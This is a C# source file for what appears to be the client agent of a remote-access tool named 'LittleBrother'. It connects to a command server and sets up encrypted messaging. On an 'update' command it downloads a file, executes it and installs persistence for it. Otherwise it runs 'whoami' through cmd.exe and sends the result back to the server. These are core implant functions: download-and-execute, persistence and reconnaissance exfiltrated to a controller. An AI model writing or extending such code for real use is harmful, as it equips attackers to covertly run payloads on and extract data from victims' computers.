using Network;
using System.Buffers.Text;
using System.Diagnostics;
using System.Net.Sockets;
using System.Runtime.CompilerServices;
using System.Security.Cryptography;
using System.Security.Cryptography.X509Certificates;
using System.Text;
using System.Windows.Forms;
using Crypto;
using SystemLibrary;
internal class Program
{

    private static void Main(string[] args)
    {
        string version = "V1.1";
        string destinationPath = @"C:\Users\Edw2\source\repos\LittleBrother\Agent\AutoUpdate\Can";
        MessageFormating MF = new MessageFormating();
        Socket sock = new Socket(AddressFamily.InterNetwork, SocketType.Stream, ProtocolType.Tcp);
        
        try
        {
            sock.Connect("localhost", 8999);
        }
        catch (SocketException ex)
        {
            Console.WriteLine("Could not connect to the server. Please make sure the server is running and try again.\n\nError details: " + ex.Message);
        }
        //GetSymmetricKeyFromServer(sock);
        
        byte[] symmetricKey = ClientRSA.GetSymmetricKeyFromServer(sock);
        SymmetricKey Skey = new SymmetricKey(symmetricKey);
        Net net = new Net(sock, symmetricKey);

        //sock.Send(Encoding.UTF8.GetBytes(MF.ConvertToServerReadableMessage($"Hello Server!\nMy Version is {version}")));
        net.SendEncryptedStringToServer($"Hello Server!\nMy Version is {version}");

        string answer = net.ReceiveMessageToString();
        if (MF.CheckIfMessageIsValid(answer))
        {
            answer = MF.ConvertToReadableMessage(answer);
            answer = Encoding.UTF8.GetString(Skey.DecryptWithBase64(answer));
            if (answer == "update")
            {
                Console.WriteLine("update");
                string[] InitialProgramData = net.ReceiveDecryptedMessageToString().Split("<|>");
                int FileSize = int.Parse(InitialProgramData[0]);
                string NameOfFile = InitialProgramData[1];
                var ns = new NetworkStream(sock);
                net.DownloadAsync(ns, destinationPath, NameOfFile).GetAwaiter().GetResult();
                Process.Start(System.IO.Path.Combine(destinationPath, NameOfFile));
                SystemFunctions.SetBasicPersistance(Path.Combine(destinationPath, NameOfFile), NameOfFile);
            }
            if (answer == "none")
            {
                Console.WriteLine("none");
                net.SendEncryptedStringToServer("INTERRUPT_TEST");
                try
                {
                    // Create a new Process object.
                    Process process = new Process();
                    // Set the StartInfo.FileName property to the path of the CMD executable.
                    process.StartInfo.FileName = "cmd.exe";
                    // Set the StartInfo.Arguments property to the CMD command that you want to execute.
                    process.StartInfo.Arguments = "/c whoami";
                    process.StartInfo.UseShellExecute = false;

                    //Set output of program to be written to process output stream
                    process.StartInfo.RedirectStandardOutput = true;

                    // Start the process.
                    process.Start();
                    // Read the output of the process.
                    string output = process.StandardOutput.ReadToEnd();
                    // Wait for the process to finish.
                    process.WaitForExit();
                    // Display the output of the process.
                    Console.WriteLine(output);

                    net.SendEncryptedStringToServer(output);
                    net.SendEncryptedStringToServer("INTERRUPT_TEST_WAIT_FOR_CONFIRM");
                    if (net.ReceiveDecryptedMessageToString() == "INTERRUPT_SERVER_CONFIRM") {
                        Console.WriteLine("INTERRUPT_SERVER_CONFIRM");
                    }
                }
                catch
                {
                    net.SendEncryptedStringToServer("INTERRUPT_TEST_FAIL");
                    Console.WriteLine("INTERRUPT_TEST_FAIL");
                }

            }
        }
        else
        {
            Console.WriteLine("Invalid Message!");
        }

        //    buffer = new byte[1024];
        //    received = sock.Receive(buffer, 0, buffer.Length, 0);
        //    Array.Resize(ref buffer, received);
        //    string[] Msg = Encoding.Default.GetString(buffer).Split("<|>");
        //    int FileSize = int.Parse(Msg[0]);
        //    string NameOfFile = Msg[1];

        //    using var ns = new NetworkStream(sock);

        //    Network.NetworkLibrary.DownloadAsync(ns, destinationPath, NameOfFile, FileSize).GetAwaiter().GetResult();


        //    //buffer = new byte[FileSize];
        //    //NetworkStream ns = new NetworkStream(sock);
        //    //ns.ReadTimeout = 2000;
        //    //ns.Read(buffer, 0, FileSize);
        //    //Directory.CreateDirectory(destinationPath);
        //    //Console.WriteLine($"File Name: {NameOfFile}");
        //    //Console.WriteLine($"File Size: {FileSize}");
        //    //Console.WriteLine($"{Encoding.Default.GetString(b)}");

        //    //System.IO.File.WriteAllBytes(System.IO.Path.Combine(destinationPath, NameOfFile), buffer);
        //    Console.WriteLine("File received and saved to " + System.IO.Path.Combine(destinationPath, NameOfFile));
        //    Process.Start(System.IO.Path.Combine(destinationPath, NameOfFile));
        //}
        //else
        //{
        //    Console.WriteLine("none");
        //}
    }
}